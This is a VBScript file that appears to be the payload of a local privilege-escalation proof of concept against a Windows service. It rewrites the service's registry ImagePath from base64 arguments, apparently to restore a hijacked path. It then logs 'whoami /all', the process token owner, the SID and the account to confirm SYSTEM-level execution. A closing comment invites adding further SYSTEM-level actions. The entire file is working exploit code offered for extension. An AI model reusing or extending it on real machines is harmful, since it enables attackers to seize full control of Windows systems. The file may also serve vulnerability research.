Option Explicit

Function DecodeUnicodeBase64(value)
    Dim document, node, stream
    Set document = CreateObject("MSXML2.DOMDocument.6.0")
    Set node = document.createElement("base64")
    node.DataType = "bin.base64"
    node.Text = value
    Set stream = CreateObject("ADODB.Stream")
    stream.Type = 1
    stream.Open
    stream.Write node.nodeTypedValue
    stream.Position = 0
    stream.Type = 2
    stream.Charset = "unicode"
    DecodeUnicodeBase64 = stream.ReadText
    stream.Close
End Function

Dim fso, shell, network, root, marker, output, file, original, serviceName
Dim locator, cim, processes, process, owner, ownerDomain, ownerSid
Dim whoamiProcess, whoamiOutput, whoamiFile
Set fso = CreateObject("Scripting.FileSystemObject")
Set shell = CreateObject("WScript.Shell")
Set network = CreateObject("WScript.Network")
Set locator = CreateObject("WbemScripting.SWbemLocator")
Set cim = locator.ConnectServer(".", "root\cimv2")
root = fso.GetParentFolderName(WScript.ScriptFullName)
marker = fso.BuildPath(root, "WavesServiceLpeResult.txt")
output = fso.BuildPath(root, "WavesSystemVbsResult.txt")

If WScript.Arguments.Count >= 2 Then
    original = DecodeUnicodeBase64(WScript.Arguments(0))
    serviceName = DecodeUnicodeBase64(WScript.Arguments(1))
    shell.RegWrite "HKLM\SYSTEM\CurrentControlSet\Services\" & serviceName & "\ImagePath", original, "REG_EXPAND_SZ"
End If

whoamiOutput = ""
On Error Resume Next
Set whoamiProcess = shell.Exec(fso.BuildPath(shell.ExpandEnvironmentStrings("%WINDIR%"), "System32\whoami.exe") & " /all")
whoamiOutput = whoamiProcess.StdOut.ReadAll
If Err.Number <> 0 Then whoamiOutput = "whoami failed: " & Err.Description
Err.Clear
On Error GoTo 0
Set whoamiFile = fso.CreateTextFile(fso.BuildPath(root, "WavesWhoamiResult.txt"), True)
whoamiFile.Write whoamiOutput
whoamiFile.Close

Set file = fso.CreateTextFile(marker, True)
file.WriteLine "account=" & shell.Environment("Process")("USERDOMAIN") & "\" & shell.Environment("Process")("USERNAME")
Set processes = cim.ExecQuery("SELECT * FROM Win32_Process WHERE Name='wscript.exe'")
For Each process In processes
    If InStr(1, CStr(process.CommandLine & ""), WScript.ScriptFullName, vbTextCompare) > 0 Then
        process.GetOwner owner, ownerDomain
        process.GetOwnerSid ownerSid
        file.WriteLine "tokenOwner=" & ownerDomain & "\" & owner
        file.WriteLine "tokenSid=" & ownerSid
        Exit For
    End If
Next
file.WriteLine "pid-host=wscript.exe"
file.WriteLine "targetService=" & serviceName
file.Close

Set file = fso.CreateTextFile(output, True)
file.WriteLine "account=" & shell.Environment("Process")("USERDOMAIN") & "\" & shell.Environment("Process")("USERNAME")
file.WriteLine "computer=" & network.ComputerName
file.WriteLine "pid-host=wscript.exe"
file.Close

' Put additional SYSTEM-level VBScript actions below this line.
